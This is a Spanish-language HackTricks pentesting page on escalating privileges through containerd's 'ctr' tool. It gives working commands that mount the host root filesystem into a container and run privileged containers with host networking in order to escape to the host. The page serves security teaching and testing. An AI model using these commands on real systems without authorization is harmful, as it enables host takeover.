# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Escalada de privilegios en Containerd (ctr)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Información básica

Ve al siguiente enlace para saber **dónde encajan `containerd` y `ctr` en la pila de contenedores**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

Si encuentras que un host tiene el comando `ctr`, la CLI nativa incluida con containerd:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

Puedes enumerar las imágenes conocidas por containerd:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Luego, **ejecuta una de esas imágenes con la raíz del host montada de forma recursiva mediante bind en la raíz del contenedor**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Ejecuta un contenedor en modo privilegiado y comprueba si es posible escapar.\
Puedes ejecutar un contenedor privilegiado usando la red del host así:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged` otorga al proceso las capacidades efectivas de Linux de quien lo invoca y elimina varios controles de aislamiento, pero la posibilidad de escapar depende del entorno; usa las técnicas mencionadas en la página siguiente para comprobarlo:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Primeros pasos con containerd](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [Implementación del comando de imagen de ctr](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [Implementación del comando run de ctr](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Documentación del kernel de Linux sobre subárboles compartidos](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [Paquete OCI de containerd: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [Opciones del comando `ctr` de containerd](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
